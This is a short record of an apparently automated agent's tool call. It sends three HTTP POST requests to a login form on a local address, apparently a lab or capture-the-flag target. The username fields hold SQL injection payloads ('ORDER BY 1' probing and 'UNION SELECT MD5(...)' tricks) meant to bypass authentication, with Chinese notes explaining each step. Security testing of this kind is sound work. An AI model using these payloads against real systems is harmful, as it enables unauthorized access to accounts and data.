# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"order_by_1","params":{"form":{"password":"pass1234","submit":"submit","username":"admin' ORDER BY 1 -- -"},"max-body-size":1024,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"验证 ORDER BY 1 正常（单列查询）","tool_name":"do_http_request"},{"identifier":"union1_col_pwd","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT MD5('pass1234') -- -"},"max-body-size":1024,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"单列 UNION 注入 MD5('pass1234') 尝试登录","tool_name":"do_http_request"},{"identifier":"union1_col_const","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT 'abc' -- -"},"max-body-size":1024,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"单列 UNION 常量对照","tool_name":"do_http_request"}],"identifier":"union_single_column"}
```

